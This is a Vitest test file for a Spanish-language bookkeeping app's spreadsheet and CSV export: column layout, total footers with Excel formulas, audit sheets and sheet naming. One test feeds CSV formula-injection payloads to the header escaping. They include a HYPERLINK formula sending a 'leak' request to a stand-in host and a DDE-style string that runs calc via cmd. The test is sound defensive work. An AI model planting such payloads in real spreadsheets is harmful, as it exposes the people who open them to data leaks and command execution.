import { describe, expect, it } from 'vitest';
import type { Account, AuditEntry, Field, SummaryResult, TransactionRow } from '../types';
import { auditToSheet, csvSafeText, csvUnsafeText, label, localStamp, sheetName, sheetToRows, summaryToSheet, transactionsToSheet } from './tabular';

const DOP = { code: 'DOP', minorDigits: 2 as const, symbol: 'RD$' };
const CLP = { code: 'CLP', minorDigits: 0 as const };

const account = (id: string, name: string): Account => ({
  id,
  workspaceId: 'w',
  name,
  type: 'cash',
  color: null,
  icon: null,
  sortOrder: 0,
  archivedAt: null,
  createdAt: '',
  updatedAt: '',
});
const field = (over: Partial<Field> & Pick<Field, 'id' | 'label' | 'type'>): Field => ({
  workspaceId: 'w',
  key: over.id,
  role: null,
  appliesTo: 'both',
  sortOrder: 0,
  showInList: false,
  active: true,
  deactivatedAt: null,
  options: [],
  ...over,
});
const row = (over: Partial<TransactionRow>): TransactionRow => ({
  id: 't',
  workspaceId: 'w',
  accountId: 'caja',
  seq: 1,
  kind: 'income',
  direction: 'in',
  amountMinor: 100,
  date: '2026-06-01',
  description: 'x',
  notes: '',
  status: 'active',
  voidReason: null,
  voidedAt: null,
  batchId: null,
  transferGroupId: null,
  counterpart: null,
  statement: null,
  recordedAt: '2026-06-01T00:00:00.000Z',
  updatedAt: '2026-06-01T00:00:00.000Z',
  values: {},
  taxes: [],
  runningMinor: null,
  split: null,
  ...over,
});

const ACCOUNTS = [account('caja', 'Caja'), account('banco', 'Banco')];
const CAT = field({
  id: 'cat',
  label: 'Categoría',
  type: 'list',
  options: [{ id: 'o1', fieldId: 'cat', key: null, label: 'Ventas', color: null, appliesTo: 'both', sortOrder: 0, active: true, mergedIntoId: null }],
});
const QTY = field({ id: 'qty', label: 'Unidades', type: 'number' });
const OK = field({ id: 'ok', label: 'Conciliado', type: 'bool' });
const OLD = field({ id: 'old', label: 'Viejo', type: 'text', active: false });
const DUE = field({ id: 'due', label: 'Vence', type: 'date', active: false });

describe('export/tabular', () => {
  it('sheetToRows neutraliza también las cabeceras (nombres de campo hostiles)', () => {
    const evil = ['=HYPERLINK("https://example.invalid/?leak","Ver")', "@SUM(1+1)*cmd|' /C calc'!A0", '+1', '-x', '\t=1'];
    const rows = sheetToRows({
      name: 'X',
      columns: [{ key: 'ok', header: 'Fecha', type: 'text' }, ...evil.map((h, i) => ({ key: `e${i}`, header: h, type: 'text' as const }))],
      rows: [],
    });
    expect(rows[0]).toEqual(['Fecha', ...evil.map((h) => `'${h}`)]);
  });
  it('csvUnsafeText es la inversa exacta de csvSafeText', () => {
    for (const text of ['-Devolución', '+1 809 555 0100', '=1+1', '@usuario', '\tx', '\rx', '\n=x', '＝1+1', '＋1', '－x', '＠x', 'normal', "'normal", "'", '', "''=x"]) {
      expect(csvUnsafeText(csvSafeText(text)), JSON.stringify(text)).toBe(text);
    }
    for (const text of ['\n=1+1', '＝1+1', '＋1', '－1', '＠SUM(1)']) expect(csvSafeText(text)).toBe(`'${text}`);
    // Un apóstrofo que no protege nada se respeta.
    expect(csvUnsafeText("'hola")).toBe("'hola");
    expect(csvUnsafeText("'-50")).toBe('-50');
  });
  it('localStamp: hora local legible y texto raro tal cual', () => {
    const d = new Date(2026, 10, 27, 3, 5);
    expect(localStamp(d.toISOString())).toBe('2026-11-27 03:05');
    expect(localStamp('no-es-fecha')).toBe('no-es-fecha');
  });
  it('transactionsToSheet: columnas por defecto, tipos y celdas', () => {
    const rows = [
      row({ id: 'a', seq: 7, amountMinor: 250050, description: 'Venta', runningMinor: 350050, values: { cat: { type: 'list', optionId: 'o1' }, qty: { type: 'number', value: 1.5 }, ok: { type: 'bool', value: true } } }),
      row({ id: 'b', kind: 'transfer', direction: 'out', amountMinor: 5000, description: 'Depósito', runningMinor: 345050, transferGroupId: 'g', counterpart: { accountId: 'banco', transactionId: 'c', seq: 3 } }),
      row({ id: 'd', kind: 'expense', direction: 'out', status: 'voided', voidReason: 'Error', notes: 'nota', runningMinor: 345050, values: { old: { type: 'text', value: 'histórico' } } }),
    ];
    const sheet = transactionsToSheet(rows, [CAT, QTY, OK, OLD, DUE], { accounts: ACCOUNTS, currency: DOP });
    expect(sheet.name).toBe('Movimientos');
    expect(sheet.currency).toEqual(DOP);
    expect(sheet.columns.map((c) => [c.key, c.type])).toEqual([
      ['date', 'date'],
      ['seq', 'integer'],
      ['account', 'text'],
      ['kind', 'text'],
      ['description', 'text'],
      ['in', 'money'],
      ['out', 'money'],
      ['running', 'money'],
      ['counterpart', 'text'],
      ['notes', 'text'],
      ['status', 'text'],
      ['voidReason', 'text'],
      ['cat', 'text'],
      ['qty', 'number'],
      ['ok', 'text'],
      ['old', 'text'], // inactivo pero con valor en estas filas
    ]);
    expect(sheet.rows[0]).toEqual(['2026-06-01', 7, 'Caja', 'Entrada', 'Venta', 250050, null, 350050, null, null, 'Activo', null, 'Ventas', 1.5, 'Sí', null]);
    expect(sheet.rows[1]?.slice(3, 9)).toEqual(['Transferencia', 'Depósito', null, 5000, 345050, 'Banco']);
    expect(sheet.rows[2]?.slice(9, 12)).toEqual(['nota', 'Anulado', 'Error']);
    expect(sheet.rows[2]?.[14]).toBe('No'); // sí/no sin valor = No (F-65)

    // Columnas elegidas; un id desconocido se ignora.
    const chosen = transactionsToSheet(rows, [CAT, QTY], { accounts: ACCOUNTS, currency: DOP, columns: ['description', 'qty', 'nope', 'out'] });
    expect(chosen.columns.map((c) => c.header)).toEqual(['Descripción', 'Unidades', 'Salida']);
    expect(chosen.rows.map((r) => r.length)).toEqual([3, 3, 3]);
    // Sin saldo corrido ni anulados, esas columnas no salen.
    const plain = transactionsToSheet([row({})], [], { accounts: ACCOUNTS, currency: DOP });
    expect(plain.columns.map((c) => c.key)).not.toContain('running');
    expect(plain.columns.map((c) => c.key)).not.toContain('voidReason');
  });

  it('el total de los movimientos va al pie, solo para Excel, y no cuenta los anulados', () => {
    const active = [row({ amountMinor: 1000 }), row({ amountMinor: 300, direction: 'out', kind: 'expense' })];
    const plain = transactionsToSheet(active, [], { accounts: ACCOUNTS, currency: DOP, columns: ['date', 'description', 'in', 'out'] });
    expect(plain.footer).toEqual([[null, 'Total', 1000, 300]]);
    expect(plain.formulas).toEqual([
      { row: 2, column: 2, formula: 'SUBTOTAL(109,C2:C3)' },
      { row: 2, column: 3, formula: 'SUBTOTAL(109,D2:D3)' },
    ]);
    expect(sheetToRows(plain)).toHaveLength(3);
    const voided = row({ amountMinor: 500, status: 'voided', voidReason: 'Error' });
    const mixed = transactionsToSheet([...active, voided], [], { accounts: ACCOUNTS, currency: DOP, columns: ['description', 'in', 'status'] });
    expect(mixed.footer).toEqual([['Total', 1000, null]]);
    expect(mixed.formulas).toEqual([{ row: 3, column: 1, formula: 'SUMIFS(B2:B4,C2:C4,"Activo")' }]);
    // Sin la columna del estado no hay forma de separarlos: mejor sin total que con uno que miente.
    expect(transactionsToSheet([...active, voided], [], { accounts: ACCOUNTS, currency: DOP, columns: ['in'] }).footer).toBeUndefined();
    expect(transactionsToSheet([voided], [], { accounts: ACCOUNTS, currency: DOP }).footer).toBeUndefined();
  });

  const LEDGER = [
    row({ kind: 'opening', amountMinor: 100_000 }),
    row({ amountMinor: 10_000 }),
    row({ kind: 'transfer', direction: 'out', amountMinor: 5_000 }),
    row({ kind: 'expense', direction: 'out', amountMinor: 700 }),
    row({ kind: 'expense', direction: 'out', amountMinor: 300, date: '2026-07-20' }),
  ];

  it('el pie separa lo que entró y salió de las transferencias, los saldos iniciales y lo programado', () => {
    const sheet = transactionsToSheet(LEDGER, [], { accounts: ACCOUNTS, currency: DOP, columns: ['kind', 'in', 'out', 'status'], today: '2026-06-15' });
    expect(sheet.rows.map((r) => r[3])).toEqual(['Activo', 'Activo', 'Activo', 'Activo', 'Programado']);
    expect(sheet.footer).toEqual([
      ['Total', 10_000, 700, null],
      ['Total transferencias', 0, 5_000, null],
      ['Total saldos iniciales', 100_000, 0, null],
      ['Total programado', 0, 300, null],
    ]);
    const money = (column: string, ...by: string[]) => `SUMIFS(${column}2:${column}6,${by.join(',')})`;
    const active = 'D2:D6,"Activo"';
    expect(sheet.formulas?.map((f) => [f.row, f.formula])).toEqual([
      [5, money('B', 'A2:A6,"Entrada"', active)], [5, money('C', 'A2:A6,"Salida"', active)],
      [6, money('B', 'A2:A6,"Transferencia"', active)], [6, money('C', 'A2:A6,"Transferencia"', active)],
      [7, money('B', 'A2:A6,"Saldo inicial"', active)], [7, money('C', 'A2:A6,"Saldo inicial"', active)],
      [8, money('B', 'D2:D6,"Programado"')], [8, money('C', 'D2:D6,"Programado"')],
    ]);
  });

  it.each([
    ['sin la columna Tipo, las transferencias no se pueden separar', ['in', 'out', 'status']],
    ['sin la columna Estado, lo programado no se puede separar', ['kind', 'in', 'out']],
  ])('%s: sin pie', (_why, columns) => {
    expect(transactionsToSheet(LEDGER, [], { accounts: ACCOUNTS, currency: DOP, columns, today: '2026-06-15' }).footer).toBeUndefined();
  });

  it('summaryToSheet aplana el split y cierra con el total', () => {
    const g = (key: string | null, label: string, i: number, o: number, c: number, split?: SummaryResult['groups']) => ({
      key,
      label,
      color: null,
      inactive: false,
      inMinor: i,
      outMinor: o,
      netMinor: i - o,
      count: c,
      ...(split ? { split } : {}),
    });
    const result = {
      groups: [g('o1', 'Ventas', 300, 0, 2, [g('2026-Q1', 'T1 2026', 100, 0, 1), g('2026-Q2', 'T2 2026', 200, 0, 1)]), g(null, 'Sin valor', 0, 50, 1, [])],
    } as unknown as SummaryResult;
    const sheet = summaryToSheet(result, { currency: CLP, groupHeader: 'Categoría', splitHeader: 'Trimestre' });
    expect(sheet.columns.map((c) => [c.header, c.type])).toEqual([
      ['Categoría', 'text'],
      ['Trimestre', 'text'],
      ['Entrada', 'money'],
      ['Salida', 'money'],
      ['Neto', 'money'],
      ['Movimientos', 'integer'],
    ]);
    expect(sheet.rows).toEqual([
      ['Ventas', null, 300, 0, 300, 2],
      ['Ventas', 'T1 2026', 100, 0, 100, 1],
      ['Ventas', 'T2 2026', 200, 0, 200, 1],
      ['Sin valor', null, 0, 50, -50, 1],
      ['Total', null, 300, 50, 250, 3],
    ]);
    // El total de Excel suma los grupos y no su detalle.
    expect(sheet.formulas?.map((f) => f.formula)).toEqual(['C', 'D', 'E', 'F'].map((c) => `SUMIFS(${c}2:${c}5,B2:B5,"=")`));
    // Moneda sin decimales: el CSV no inventa ".00".
    expect(sheetToRows(sheet).at(-1)).toEqual(['Total', null, '300', '50', '250', 3]);
  });

  it('auditToSheet traduce el mensaje y resume los cambios', () => {
    const entry: AuditEntry = {
      id: 'a1',
      workspaceId: 'w',
      at: '2026-06-15T12:00:00.000Z',
      action: 'edit',
      entityType: 'transaction',
      entityId: 't1',
      accountId: 'caja',
      batchId: null,
      message: 'audit.tx.edit',
      params: { seq: 7, extra: { nested: true } },
      changes: [
        { entityId: 't1', path: 'amount_minor', old: 100, new: 200 },
        { entityId: 't1', path: 'description', old: 'a', new: 'b' },
      ],
    };
    const t = (key: string, p?: Readonly<Record<string, string | number>>) =>
      key === 'audit.tx.edit' ? `Editó el movimiento nº ${p?.['seq']}` : key;
    const sheet = auditToSheet([entry], { accounts: ACCOUNTS }, t);
    expect(sheet.rows).toEqual([
      ['2026-06-15T12:00:00.000Z', 'edit', 'transaction', 'Caja', 'Editó el movimiento nº 7', 'amount_minor: 100 → 200; description: a → b'],
    ]);
    // Sin traducción, la clave cruda queda visible solo si no hay texto por defecto.
    expect(auditToSheet([entry]).rows[0]?.[4]).toBe('audit.tx.edit');
  });

  it('auditToSheet dice con quién se hizo, y sin asistente es la hoja de siempre', () => {
    const entry: AuditEntry = { id: 'a1', workspaceId: 'w', at: '2026-06-15T12:00:00.000Z', action: 'edit', entityType: 'transaction', entityId: 't1', accountId: null, batchId: null, message: 'audit.tx.edit', params: {}, changes: [] };
    const own = (client: string): AuditEntry => ({ ...entry, author: { via: 'assistant', client, model: null } });
    expect(auditToSheet([entry]).columns.map((c) => c.key)).not.toContain('author');
    const sheet = auditToSheet([entry, own('Claude'), own('')]);
    const at = sheet.columns.findIndex((c) => c.key === 'author');
    expect(sheet.columns[at]!.header).toBe('Hecho con');
    expect(sheet.rows.map((r) => r[at])).toEqual([null, 'Claude', 'Asistente']);
  });

  it('label usa t, cae al español y sheetName cumple las reglas de Excel', () => {
    expect(label(undefined, 'export.meta.period', { label: 'junio 2026' })).toBe('Periodo: junio 2026');
    expect(label((k) => k, 'export.total')).toBe('Total');
    expect(label(() => 'Sum', 'export.total')).toBe('Sum');
    const taken = new Set<string>();
    expect(sheetName('Gastos: enero/febrero [2026]?', taken)).toBe('Gastos enero febrero 2026');
    expect(sheetName('Resumen', taken)).toBe('Resumen');
    expect(sheetName('resumen', taken)).toBe('resumen (2)');
    expect(sheetName('x'.repeat(40), taken)).toHaveLength(31);
    expect(sheetName('***', taken)).toBe('Hoja');
  });
});
